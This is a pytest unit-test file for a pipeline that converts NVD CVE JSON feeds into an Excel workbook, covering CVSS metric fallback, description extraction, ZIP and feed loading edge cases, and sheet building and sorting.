"""Unit tests for json_to_xlsx extract helpers and edge-case feeds."""

import json
import sys
import zipfile
from pathlib import Path

import pytest
from openpyxl import load_workbook

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from download_nvd import (  # noqa: E402
    collect_feed_links,
    download_feed,
    extract_zip_safely,
    zip_filename,
)
from json_to_xlsx import (  # noqa: E402
    build_workbook,
    collect_feed_files,
    fit_column_widths,
    truncate_summary,
)
from run_pipeline import run_command  # noqa: E402
from utils import (  # noqa: E402
    clean_text,
    extract_cvss_data,
    extract_english_description,
    extract_entry,
    feed_year,
    find_best_cvss_metric,
    load_vulnerabilities,
)
from validate_xlsx import (  # noqa: E402
    build_json_lookup,
    validate_workbook,
)
from validate_xlsx import extract_entry as validate_extract_entry  # noqa: E402

FIXTURE = Path(__file__).parent / "fixtures" / "sample_cve.json"


@pytest.fixture(scope="module")
def sample_vulns():
    with open(FIXTURE, encoding="utf-8") as f:
        data = json.load(f)
    return data["vulnerabilities"]


def test_clean_text_normalizes_line_endings():
    assert clean_text("a\r\nb\rc") == "a\nb\nc"
    assert clean_text(None) == ""
    assert clean_text(42) == "42"


def test_extract_entry_primary_cvss_v31(sample_vulns):
    extracted = extract_entry(sample_vulns[0]["cve"])
    assert extracted["cve_id"] == "CVE-2024-0001"
    assert extracted["description"] == "A sample vulnerability for unit tests.\nSecond line."
    assert extracted["published"] == "2024-01-15T10:00:00.000"
    assert extracted["lastModified"] == "2024-01-16T12:00:00.000"
    assert extracted["baseScore"] == 9.8
    assert extracted["severity"] == "CRITICAL"
    assert extracted["vectorString"].startswith("CVSS:3.1/")


def test_extract_entry_falls_back_to_secondary_metric(sample_vulns):
    extracted = extract_entry(sample_vulns[1]["cve"])
    assert extracted["cve_id"] == "CVE-2023-9999"
    assert extracted["baseScore"] == 5.0
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"] == "AV:N/AC:L/Au:N/C:P/I:P/A:P"


def test_extract_entry_empty_cve():
    extracted = extract_entry({})
    assert extracted["cve_id"] == ""
    assert extracted["description"] == ""
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == ""
    assert extracted["vectorString"] == ""


def test_extract_entry_missing_and_null_fields():
    extracted = extract_entry(
        {
            "id": None,
            "descriptions": None,
            "metrics": None,
            "published": None,
            "lastModified": None,
        }
    )
    assert extracted["cve_id"] == ""
    assert extracted["description"] == ""
    assert extracted["published"] == ""
    assert extracted["lastModified"] == ""
    assert extracted["baseScore"] == ""


def test_extract_entry_non_dict_and_malformed_metrics():
    assert extract_entry(None)["cve_id"] == ""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "ok"}, "skip-me"],
            "metrics": {
                "cvssMetricV31": [None, {"type": "Primary", "cvssData": None}],
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == "ok"
    assert extracted["baseScore"] == ""
    assert extracted["vectorString"] == ""


def test_collect_feed_links_empty_and_relative(tmp_path):
    assert collect_feed_links("") == []
    assert collect_feed_links("<html></html>") == []
    html = """
    <a href="/feeds/json/cve/2.0/nvdcve-2.0-2024.json.zip">2024</a>
    <a href="https://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-modified.json.zip">mod</a>
    <a href="/feeds/json/cve/1.1/nvdcve-1.1-2024.json.zip">ignore</a>
    """
    links = collect_feed_links(html)
    assert len(links) == 2
    assert all(link.startswith("https://nvd.nist.gov/") for link in links)
    assert any(link.endswith("nvdcve-2.0-2024.json.zip") for link in links)


def test_extract_zip_safely_empty_and_corrupt(tmp_path):
    dest = tmp_path / "out"
    dest.mkdir()
    missing = tmp_path / "missing.zip"
    assert extract_zip_safely(missing, dest) is False

    empty = tmp_path / "empty.zip"
    empty.write_bytes(b"")
    assert extract_zip_safely(empty, dest) is False

    corrupt = tmp_path / "corrupt.zip"
    corrupt.write_bytes(b"not-a-zip")
    assert extract_zip_safely(corrupt, dest) is False

    good = tmp_path / "good.zip"
    with zipfile.ZipFile(good, "w") as zf:
        zf.writestr("nvdcve-2.0-2024.json", '{"vulnerabilities":[]}')
    assert extract_zip_safely(good, dest) is True
    assert (dest / "nvdcve-2.0-2024.json").is_file()


def test_load_vulnerabilities_empty_and_invalid(tmp_path):
    empty_feed = tmp_path / "nvdcve-2.0-2024.json"
    empty_feed.write_text('{"vulnerabilities": []}', encoding="utf-8")
    assert load_vulnerabilities(empty_feed) == []

    missing_key = tmp_path / "nvdcve-2.0-2023.json"
    missing_key.write_text("{}", encoding="utf-8")
    assert load_vulnerabilities(missing_key) == []

    bad_type = tmp_path / "nvdcve-2.0-2022.json"
    bad_type.write_text('{"vulnerabilities": {}}', encoding="utf-8")
    assert load_vulnerabilities(bad_type) == []

    corrupt = tmp_path / "nvdcve-2.0-2021.json"
    corrupt.write_text("{not-json", encoding="utf-8")
    assert load_vulnerabilities(corrupt) == []


def test_build_workbook_empty_dir_and_empty_feed(tmp_path):
    empty_dir = tmp_path / "empty_data"
    empty_dir.mkdir()
    out = tmp_path / "empty.xlsx"
    build_workbook(data_dir=empty_dir, output_file=out)
    assert out.is_file()
    wb = load_workbook(out)
    try:
        assert wb.sheetnames == ["INDEX"]
        assert wb["INDEX"].cell(1, 1).value == "CVE ID"
    finally:
        wb.close()

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {},
                    {"cve": None},
                    {"cve": {"id": "CVE-2024-42", "descriptions": [], "metrics": {}}},
                ]
            }
        ),
        encoding="utf-8",
    )
    out2 = tmp_path / "partial.xlsx"
    build_workbook(data_dir=data_dir, output_file=out2)
    wb2 = load_workbook(out2)
    try:
        assert "INDEX" in wb2.sheetnames
        assert "2024" in wb2.sheetnames
        # three rows attempted (header + 3 vulns including blanks)
        assert wb2["2024"].max_row == 4
        assert wb2["2024"].cell(4, 1).value == "CVE-2024-42"
    finally:
        wb2.close()


def test_build_workbook_multiple_years(tmp_path):
    """Test build_workbook processes multiple yearly files."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # 2024 data
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-0001",
                            "descriptions": [{"lang": "en", "value": "Vuln 2024"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    # 2023 data
    (data_dir / "nvdcve-2.0-2023.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2023-0001",
                            "descriptions": [{"lang": "en", "value": "Vuln 2023"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "multiyear.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        assert "2024" in wb.sheetnames
        assert "2023" in wb.sheetnames
        assert "INDEX" in wb.sheetnames
        # Check INDEX has entries from both years
        idx_ws = wb["INDEX"]
        assert (
            idx_ws.cell(2, 1).value == "CVE-2024-0001" or idx_ws.cell(2, 1).value == "CVE-2023-0001"
        )
        assert (
            idx_ws.cell(3, 1).value == "CVE-2024-0001" or idx_ws.cell(3, 1).value == "CVE-2023-0001"
        )
    finally:
        wb.close()


def test_build_workbook_skips_invalid_filenames(tmp_path):
    """Test build_workbook skips files that don't match naming pattern."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    # File without the proper prefix
    (data_dir / "other-2024.json").write_text(
        json.dumps({"vulnerabilities": []}),
        encoding="utf-8",
    )
    # File with wrong format
    (data_dir / "nvdcve-1.0-2024.json").write_text(
        json.dumps({"vulnerabilities": []}),
        encoding="utf-8",
    )

    out = tmp_path / "skip.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        # Should only have INDEX sheet or no year sheets matching the pattern
        assert "INDEX" in wb.sheetnames
    finally:
        wb.close()


def test_validate_extract_entry_none_descriptions():
    """Test extract_entry from validate_xlsx handles None descriptions."""
    extracted = validate_extract_entry({"descriptions": None})
    assert extracted["cve_id"] == ""
    assert extracted["description"] == ""


def test_validate_extract_entry_none_metrics():
    """Test extract_entry from validate_xlsx handles None metrics."""
    extracted = validate_extract_entry({"metrics": None})
    assert extracted["cve_id"] == ""
    assert extracted["baseScore"] == ""


def test_validate_extract_entry_empty_cve():
    """Test extract_entry from validate_xlsx handles empty dict."""
    extracted = validate_extract_entry({})
    assert extracted["cve_id"] == ""
    assert extracted["description"] == ""
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == ""


def test_validate_extract_entry_mixed_none_and_valid():
    """Test extract_entry from validate_xlsx handles mixed None/valid fields."""
    extracted = validate_extract_entry(
        {
            "id": None,
            "descriptions": [{"lang": "en", "value": "ok"}],
            "metrics": {
                "cvssMetricV31": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "baseScore": 7.5,
                            "baseSeverity": "HIGH",
                            "vectorString": "CVSS:3.1/AV:N",
                        },
                    }
                ]
            },
            "published": None,
            "lastModified": None,
        }
    )
    assert extracted["cve_id"] == ""
    assert extracted["description"] == "ok"
    assert extracted["baseScore"] == "7.5"
    assert extracted["severity"] == "HIGH"
    assert extracted["vectorString"] == "CVSS:3.1/AV:N"


def test_validate_extract_entry_cvssv2_secondary():
    """Test extract_entry falls back to secondary CVSS V2 metric."""
    extracted = validate_extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [{"type": "Secondary", "cvssData": None}],
                "cvssMetricV2": [
                    {
                        "type": "Secondary",
                        "baseSeverity": "MEDIUM",
                        "cvssData": {
                            "version": "2.0",
                            "vectorString": "AV:N/AC:L/Au:N/C:P/I:P/A:P",
                            "baseScore": 5.0,
                        },
                    }
                ],
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == "5.0"
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"] == "AV:N/AC:L/Au:N/C:P/I:P/A:P"


def test_normalize_preserves_integers():
    """Test normalize preserves integer representation (9 -> '9', not '9.0')."""
    from validate_xlsx import normalize

    # Integer should stay as integer string
    assert normalize(9) == "9"
    assert normalize(5) == "5"
    # Float should normalize
    assert normalize(9.8) == "9.8"
    assert normalize(5.0) == "5.0"
    # String integers should be preserved
    assert normalize("9") == "9"
    assert normalize("5") == "5"
    # String floats should normalize
    assert normalize("9.8") == "9.8"
    assert normalize("5.0") == "5.0"
    # None and empty string
    assert normalize(None) == ""
    assert normalize("") == ""
    # Regular text should be cleaned
    assert normalize("hello") == "hello"
    assert normalize("a\r\nb") == "a\nb"


def test_extract_entry_no_metrics():
    """Test extract_entry returns empty metric fields when no metrics present."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == "test"
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == ""
    assert extracted["vectorString"] == ""


def test_extract_entry_empty_descriptions_list():
    """Test extract_entry with empty descriptions list."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [],
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == ""


def test_extract_entry_non_english_descriptions_only():
    """Test extract_entry when only non-English descriptions exist."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [
                {"lang": "es", "value": "Spanish description"},
                {"lang": "fr", "value": "French description"},
            ],
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == ""


def test_extract_entry_mixed_description_langs():
    """Test extract_entry picks first English description."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [
                {"lang": "es", "value": "Spanish"},
                {"lang": "en", "value": "English primary"},
                {"lang": "en", "value": "English secondary"},
            ],
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == "English primary"


def test_extract_entry_cvssv40_primary():
    """Test extract_entry finds Primary CVSS V4.0 metric."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "4.0",
                            "vectorString": "CVSS:4.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            "baseScore": 8.8,
                            "baseSeverity": "CRITICAL",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 8.8
    assert extracted["severity"] == "CRITICAL"
    assert extracted["vectorString"].startswith("CVSS:4.0/")


def test_validate_extract_entry_cvssv40_primary():
    """Test validate_extract_entry finds Primary CVSS V4.0 metric."""
    extracted = validate_extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "4.0",
                            "vectorString": "CVSS:4.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                            "baseScore": 8.8,
                            "baseSeverity": "CRITICAL",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == "8.8"
    assert extracted["severity"] == "CRITICAL"
    assert extracted["vectorString"].startswith("CVSS:4.0/")


def test_validate_extract_entry_tertiary_fallback():
    """Test validate_extract_entry falls back through all priority levels."""
    extracted = validate_extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [{"type": "Secondary", "cvssData": None}],
                "cvssMetricV2": [{"type": "Secondary", "baseSeverity": "MEDIUM"}],
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    # Should fall back to V2 metric without valid cvssData
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"] == ""


def test_extract_entry_cvssv40_primary_without_vector():
    """Test extract_entry handles CVSS V4.0 primary without vectorString."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Primary",
                        "cvssData": {"version": "4.0", "baseScore": 7.5, "baseSeverity": "HIGH"},
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 7.5
    assert extracted["severity"] == "HIGH"
    assert extracted["vectorString"] == ""


def test_extract_entry_cvssv30_primary():
    """Test extract_entry finds Primary CVSS V3.0 metric."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV30": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "3.0",
                            "vectorString": "CVSS:3.0/AV:N/AC:L/Au:N/C:P/I:P/A:P",
                            "baseScore": 5.0,
                            "baseSeverity": "MEDIUM",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 5.0
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"].startswith("CVSS:3.0/")


def test_extract_entry_cvss_fallback_no_primary():
    """Test extract_entry falls back to secondary metric when no primary exists."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [
                    {
                        "type": "Secondary",
                        "cvssData": {
                            "baseScore": 6.5,
                            "baseSeverity": "MEDIUM",
                            "vectorString": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:P/I:P/A:P",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    # Should use secondary when no primary exists
    assert extracted["baseScore"] == 6.5
    assert extracted["severity"] == "MEDIUM"


def test_extract_entry_cvss_null_baseScore():
    """Test extract_entry handles null baseScore in cvssData."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [
                    {"type": "Primary", "cvssData": {"baseScore": None, "baseSeverity": "LOW"}}
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == "LOW"


def test_build_workbook_with_cve_data(tmp_path):
    """Test build_workbook correctly processes CVE data with full metrics."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1000",
                            "published": "2024-01-15T00:00:00.000",
                            "descriptions": [{"lang": "en", "value": "Test vulnerability 1"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 9.8,
                                            "baseSeverity": "CRITICAL",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "cve_data.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        assert "2024" in wb.sheetnames
        # Check row 2 has the CVE data
        ws = wb["2024"]
        assert ws.cell(2, 1).value == "CVE-2024-1000"
        assert ws.cell(2, 2).value == "Test vulnerability 1"
        assert ws.cell(2, 5).value == 9.8  # baseScore
        assert ws.cell(2, 6).value == "CRITICAL"  # severity
    finally:
        wb.close()


def test_build_workbook_index_sorting(tmp_path):
    """Test that INDEX sheet is sorted by CVE ID in reverse order."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # Add CVEs in a single file with multiple entries
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-0003",
                            "descriptions": [{"lang": "en", "value": "Third"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-0001",
                            "descriptions": [{"lang": "en", "value": "First"}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-0002",
                            "descriptions": [{"lang": "en", "value": "Second"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "sorted.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        idx_ws = wb["INDEX"]
        # Check sorting: should be reverse alphabetical by CVE ID
        assert idx_ws.cell(2, 1).value == "CVE-2024-0003"
        assert idx_ws.cell(3, 1).value == "CVE-2024-0002"
        assert idx_ws.cell(4, 1).value == "CVE-2024-0001"
    finally:
        wb.close()


def test_extract_entry_empty_strings():
    """Test extract_entry handles empty strings in various fields."""
    extracted = extract_entry(
        {
            "id": "",
            "published": "",
            "lastModified": "",
            "descriptions": [{"lang": "en", "value": ""}],
            "metrics": {
                "cvssMetricV31": [
                    {
                        "type": "Primary",
                        "cvssData": {"baseScore": 0, "baseSeverity": "", "vectorString": ""},
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == ""
    assert extracted["published"] == ""
    assert extracted["lastModified"] == ""
    assert extracted["description"] == ""
    assert extracted["baseScore"] == 0
    assert extracted["severity"] == ""
    assert extracted["vectorString"] == ""


def test_normalize_handles_non_numeric_strings():
    """Test normalize handles non-numeric strings gracefully."""
    from validate_xlsx import normalize

    assert normalize("hello world") == "hello world"
    assert normalize("CVE-2020-1") == "CVE-2020-1"
    # String with newlines should be normalized
    assert normalize("line1\r\nline2") == "line1\nline2"


def test_load_vulnerabilities_os_error(tmp_path):
    """Test load_vulnerabilities handles OS errors gracefully."""
    # Create a file in a non-existent directory path
    non_existent = tmp_path / "nonexistent" / "nvdcve-2.0-2024.json"
    result = load_vulnerabilities(non_existent)
    assert result == []


def test_extract_entry_vector_only_cvssv2():
    """Test extract_entry handles CVSS V2 metric with vectorString only."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV2": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "2.0",
                            "vectorString": "AV:N/AC:L/Au:N/C:P/I:P/A:P",
                            "baseScore": 5.0,
                            "baseSeverity": "MEDIUM",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 5.0
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"] == "AV:N/AC:L/Au:N/C:P/I:P/A:P"


def test_extract_entry_cvssv40_secondary():
    """Test extract_entry finds Secondary CVSS V4.0 metric."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Secondary",
                        "cvssData": {
                            "version": "4.0",
                            "baseScore": 6.5,
                            "baseSeverity": "MEDIUM",
                            "vectorString": "CVSS:4.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 6.5
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"].startswith("CVSS:4.0/")


def test_extract_entry_cvssv40_primary_without_severity():
    """Test extract_entry handles CVSS V4.0 primary without baseSeverity."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "4.0",
                            "baseScore": 7.5,
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 7.5
    assert extracted["severity"] == ""
    assert extracted["vectorString"] == ""


def test_normalize_edge_cases():
    """Test normalize handles edge cases gracefully."""
    from validate_xlsx import normalize

    # Negative number as string
    assert normalize("-1") == "-1"
    # String that looks like a float
    assert normalize("3.14") == "3.14"
    # Mixed whitespace
    assert normalize("  hello  ") == "  hello  "
    # Empty string with whitespace
    assert normalize("  ") == "  "


def test_normalize_bool_is_int():
    """Test normalize treats bool as int (Python subclass relationship).

    In Python, bool is a subclass of int, so normalize(True) returns "True"
    and normalize(False) returns "False" via the int-handling path."""
    from validate_xlsx import normalize

    assert normalize(True) == "True"
    assert normalize(False) == "False"


def test_extract_entry_multiple_primary_metrics():
    """Test extract_entry uses first Primary metric found."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV31": [
                    {
                        "type": "Secondary",
                        "cvssData": {
                            "baseScore": 5.0,
                            "baseSeverity": "MEDIUM",
                            "vectorString": "AV:N",
                        },
                    },
                    {
                        "type": "Primary",
                        "cvssData": {
                            "baseScore": 7.5,
                            "baseSeverity": "HIGH",
                            "vectorString": "CVSS:3.1/AV:N",
                        },
                    },
                    {
                        "type": "Primary",
                        "cvssData": {
                            "baseScore": 9.8,
                            "baseSeverity": "CRITICAL",
                            "vectorString": "CVSS:3.1/AV:N/AC:L",
                        },
                    },
                ]
            },
        }
    )
    # Should use the first Primary metric
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == 7.5
    assert extracted["severity"] == "HIGH"


def test_extract_entry_no_english_descriptions():
    """Test extract_entry when all descriptions are non-English."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [
                {"lang": "es", "value": "Spanish description"},
                {"lang": "fr", "value": "French description"},
            ],
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == ""


def test_validate_extract_entry_cvssv40_secondary():
    """Test validate_extract_entry finds Secondary CVSS V4.0 metric."""
    extracted = validate_extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Secondary",
                        "cvssData": {
                            "version": "4.0",
                            "baseScore": 6.5,
                            "baseSeverity": "MEDIUM",
                            "vectorString": "CVSS:4.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L",
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == "6.5"
    assert extracted["severity"] == "MEDIUM"
    assert extracted["vectorString"].startswith("CVSS:4.0/")


def test_validate_extract_entry_cvssv40_primary_without_severity():
    """Test validate_extract_entry handles CVSS V4.0 primary without baseSeverity."""
    extracted = validate_extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": [{"lang": "en", "value": "test"}],
            "metrics": {
                "cvssMetricV40": [
                    {
                        "type": "Primary",
                        "cvssData": {
                            "version": "4.0",
                            "baseScore": 7.5,
                        },
                    }
                ]
            },
        }
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["baseScore"] == "7.5"
    assert extracted["severity"] == ""
    assert extracted["vectorString"] == ""


def test_normalize_negative_and_special():
    """Test normalize handles negative numbers and special strings."""
    from validate_xlsx import normalize

    assert normalize("-5") == "-5"
    assert normalize("-5.0") == "-5.0"
    assert normalize("CVE-2020-1") == "CVE-2020-1"
    assert normalize("") == ""
    assert normalize(None) == ""


def test_build_workbook_summary_truncation_exact_200_chars(tmp_path):
    """Test that descriptions exactly 200 chars are not truncated with '...'."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    # Create a description exactly 200 characters long
    desc_200 = "x" * 200
    desc_201 = "x" * 201

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-0001",
                            "descriptions": [{"lang": "en", "value": desc_200}],
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-0002",
                            "descriptions": [{"lang": "en", "value": desc_201}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "trunc.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        idx_ws = wb["INDEX"]
        # Since sorting is reverse alphabetical by CVE ID:
        # CVE-2024-0002 comes first in the INDEX (sorted Z-A)
        # Row 2: CVE-2024-0002 (201 chars → summary should have '...')
        # Row 3: CVE-2024-0001 (200 chars → summary should NOT have '...')
        assert idx_ws.cell(2, 1).value == "CVE-2024-0002"
        assert idx_ws.cell(2, 5).value == desc_200 + "..."  # 201 chars → truncated
        assert idx_ws.cell(3, 1).value == "CVE-2024-0001"
        assert idx_ws.cell(3, 5).value == desc_200  # exactly 200 → no truncation
    finally:
        wb.close()


def test_build_workbook_index_year_column(tmp_path):
    """Test that INDEX sheet includes the year column correctly."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2023.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2023-0001",
                            "descriptions": [{"lang": "en", "value": "Test"}],
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "year_test.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)
    wb = load_workbook(out)
    try:
        idx_ws = wb["INDEX"]
        # Year column should be "2023"
        assert idx_ws.cell(2, 2).value == "2023"
    finally:
        wb.close()


def test_clean_text_with_only_cr():
    """Test clean_text handles lone CR characters."""
    assert clean_text("a\nb\rc") == "a\nb\nc"
    assert clean_text("\r\r") == "\n\n"
    assert clean_text("\r\n\r") == "\n"


def test_extract_entry_with_empty_metrics_dict():
    """Test extract_entry handles empty metrics dict."""
    extracted = extract_entry(
        {"id": "CVE-2020-1", "descriptions": [{"lang": "en", "value": "test"}], "metrics": {}}
    )
    assert extracted["cve_id"] == "CVE-2020-1"
    assert extracted["description"] == "test"
    assert extracted["baseScore"] == ""
    assert extracted["severity"] == ""


def test_extract_entry_with_list_descriptions_non_dict_items(tmp_path):
    """Test extract_entry skips non-dict items in descriptions list."""
    extracted = extract_entry(
        {
            "id": "CVE-2020-1",
            "descriptions": ["string only", {"lang": "en", "value": "valid"}],
        }
    )
    assert extracted["description"] == "valid"


def test_load_vulnerabilities_empty_file(tmp_path):
    """Test load_vulnerabilities handles empty file."""
    empty_file = tmp_path / "nvdcve-2.0-2024.json"
    empty_file.write_text("", encoding="utf-8")
    result = load_vulnerabilities(empty_file)
    assert result == []


def test_load_vulnerabilities_non_list_vulnerabilities_key(tmp_path):
    """Test load_vulnerabilities handles non-list 'vulnerabilities' key."""
    bad_type = tmp_path / "nvdcve-2.0-2022.json"
    bad_type.write_text('{"vulnerabilities": {}}', encoding="utf-8")
    assert load_vulnerabilities(bad_type) == []


# --- Tests for download_nvd.zip_filename ---


def test_zip_filename_strips_query_and_fragment():
    """Test zip_filename strips query strings and fragments."""
    assert zip_filename("https://nvd.nist.gov/feeds/nvdcve-2.0-2024.json.zip") == (
        "nvdcve-2.0-2024.json.zip"
    )
    assert (
        zip_filename("https://nvd.nist.gov/feeds/nvdcve-2.0-2024.json.zip?u=abc&v=1#frag")
        == "nvdcve-2.0-2024.json.zip"
    )
    assert zip_filename("nvdcve-2.0-modified.json.zip") == "nvdcve-2.0-modified.json.zip"


# --- Tests for json_to_xlsx.truncate_summary ---


def test_truncate_summary_short():
    """Test truncate_summary with short strings."""
    assert truncate_summary("short") == "short"
    assert truncate_summary("") == ""
    assert truncate_summary("x" * 199) == "x" * 199
    assert truncate_summary("x" * 200) == "x" * 200


